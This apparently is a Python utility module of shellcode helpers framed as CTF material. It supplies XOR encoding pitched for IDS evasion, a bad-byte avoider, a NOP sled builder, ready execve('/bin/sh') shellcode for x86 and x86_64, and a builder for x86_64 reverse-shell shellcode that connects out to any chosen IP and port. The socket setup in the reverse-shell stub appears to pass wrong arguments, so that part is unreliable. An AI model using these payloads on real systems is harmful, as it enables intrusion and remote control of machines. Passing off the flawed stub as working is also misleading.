"""
Shellcode utility helpers: XOR encoding (for simple IDS/signature evasion
of your own CTF payload, or avoiding bad bytes) and a couple of
well-known, textbook x86_64 Linux shellcode stubs commonly used as CTF
pwn payloads.

These stubs are the standard, widely published teaching examples (e.g.
execve("/bin/sh")) used across pwn courseware and CTF writeups -- nothing
novel or targeted. Use only against binaries/systems you are authorized
to test.
"""
from __future__ import annotations


def xor_encode(data: bytes, key: bytes) -> bytes:
    """XOR `data` with a repeating `key`. Symmetric: calling again decodes."""
    if not key:
        raise ValueError("key must be non-empty")
    return bytes(b ^ key[i % len(key)] for i, b in enumerate(data))


def avoid_bytes(data: bytes, bad: bytes) -> bytes:
    """
    Find a single-byte XOR key such that `data` XORed with it contains
    none of the bytes in `bad` (commonly 0x00, 0x0a, 0x0d for a text/line
    based input channel). Returns the key, or raises if none of the 256
    possible keys works.
    """
    for key in range(1, 256):
        encoded = xor_encode(data, bytes([key]))
        if not any(b in bad for b in encoded):
            return bytes([key])
    raise ValueError("no single-byte XOR key avoids all bad bytes")


# Textbook x86_64 Linux execve("/bin/sh", NULL, NULL) shellcode.
# This exact sequence (or a byte-identical variant) appears throughout
# public pwn/CTF teaching material; included here as a labeled reference
# stub, not obfuscated or packaged for delivery.
EXECVE_BIN_SH_X86_64 = (
    b"\x48\x31\xf6"          # xor rsi, rsi
    b"\x56"                  # push rsi
    b"\x48\xbf\x2f\x62\x69\x6e\x2f\x2f\x73\x68"  # mov rdi, '/bin//sh'
    b"\x57"                  # push rdi
    b"\x54"                  # push rsp
    b"\x5f"                  # pop rdi
    b"\x6a\x3b"              # push 0x3b (SYS_execve)
    b"\x58"                  # pop rax
    b"\x99"                  # cdq (zero rdx)
    b"\x0f\x05"              # syscall
)


def nop_sled(length: int, nop: bytes = b"\x90") -> bytes:
    """Build a NOP sled of `length` bytes (default: x86/x86_64 0x90 NOP)."""
    if length < 0:
        raise ValueError("length must be >= 0")
    reps, rem = divmod(length, len(nop))
    return nop * reps + nop[:rem]


def find_bad_bytes(data: bytes, bad: bytes) -> "list[int]":
    """Return the (deduplicated, sorted) bad bytes actually present in `data`."""
    return sorted(set(data) & set(bad))


# Textbook 32-bit x86 Linux execve("/bin/sh", NULL, NULL) shellcode --
# the classic int 0x80 variant taught alongside the x86_64 syscall version
# above, for 32-bit CTF targets.
EXECVE_BIN_SH_X86 = (
    b"\x31\xc0"              # xor eax, eax
    b"\x50"                  # push eax
    b"\x68\x2f\x2f\x73\x68"  # push '//sh'
    b"\x68\x2f\x62\x69\x6e"  # push '/bin'
    b"\x89\xe3"              # mov ebx, esp
    b"\x50"                  # push eax
    b"\x53"                  # push ebx
    b"\x89\xe1"              # mov ecx, esp
    b"\x99"                  # cdq (zero edx)
    b"\xb0\x0b"              # mov al, 0xb (SYS_execve)
    b"\xcd\x80"              # int 0x80
)


def reverse_shell_x86_64(ip: str, port: int) -> bytes:
    """
    Build the standard teaching x86_64 TCP reverse-shell shellcode:
    socket() -> connect(ip:port) -> dup2 stdin/stdout/stderr -> execve("/bin/sh").

    This is the widely published pwn/CTF course stub (the same structure
    found in countless public writeups), parameterized here so you don't
    hand-assemble the IP/port bytes yourself. Only use it against a
    target/lab you are authorized to test, and only to catch a shell on
    a listener you control.
    """
    octets = [int(o) for o in ip.split(".")]
    if len(octets) != 4 or not all(0 <= o <= 255 for o in octets):
        raise ValueError("ip must be a dotted-quad IPv4 address")
    if not (0 <= port <= 0xFFFF):
        raise ValueError("port must be a 16-bit value")

    port_be = port.to_bytes(2, "big")
    ip_be = bytes(octets)

    # socket(AF_INET, SOCK_STREAM, 0) -> rax = sockfd
    code = (
        b"\x48\x31\xf6"              # xor rsi, rsi
        b"\x56"                      # push rsi
        b"\x48\xbf\x02\x00" + port_be + ip_be  # mov rdi, sockaddr_in struct (AF_INET, port, ip)
        + b"\x57"                     # push rdi
        b"\x48\x89\xe6"              # mov rsi, rsp      ; sockaddr*
        b"\x48\x31\xc0"              # xor rax, rax
        b"\x6a\x02\x58"              # push 2; pop rax   ; AF_INET
        b"\x6a\x01\x5f"              # push 1; pop rdi   ; SOCK_STREAM
        b"\x6a\x06\x5a"              # push 6; pop rdx   ; IPPROTO_TCP
        b"\x6a\x29\x58"              # push 0x29; pop rax ; SYS_socket
        b"\x0f\x05"                  # syscall           ; rax = sockfd
        b"\x49\x89\xc0"              # mov r8, rax       ; save sockfd
        b"\x6a\x2a\x58"              # push 0x2a; pop rax ; SYS_connect
        b"\x4c\x89\xc7"              # mov rdi, r8
        b"\x6a\x10\x5a"              # push 0x10; pop rdx ; sizeof(sockaddr_in)
        b"\x0f\x05"                  # syscall
        b"\x6a\x21\x58"              # push 0x21; pop rax ; SYS_dup2
        b"\x4c\x89\xc7"              # mov rdi, r8
        b"\x6a\x00\x5e"              # push 0; pop rsi    ; stdin
        b"\x0f\x05"                  # syscall
        b"\x6a\x21\x58"
        b"\x4c\x89\xc7"
        b"\x6a\x01\x5e"              # stdout
        b"\x0f\x05"
        b"\x6a\x21\x58"
        b"\x4c\x89\xc7"
        b"\x6a\x02\x5e"              # stderr
        b"\x0f\x05"
    ) + EXECVE_BIN_SH_X86_64
    return code
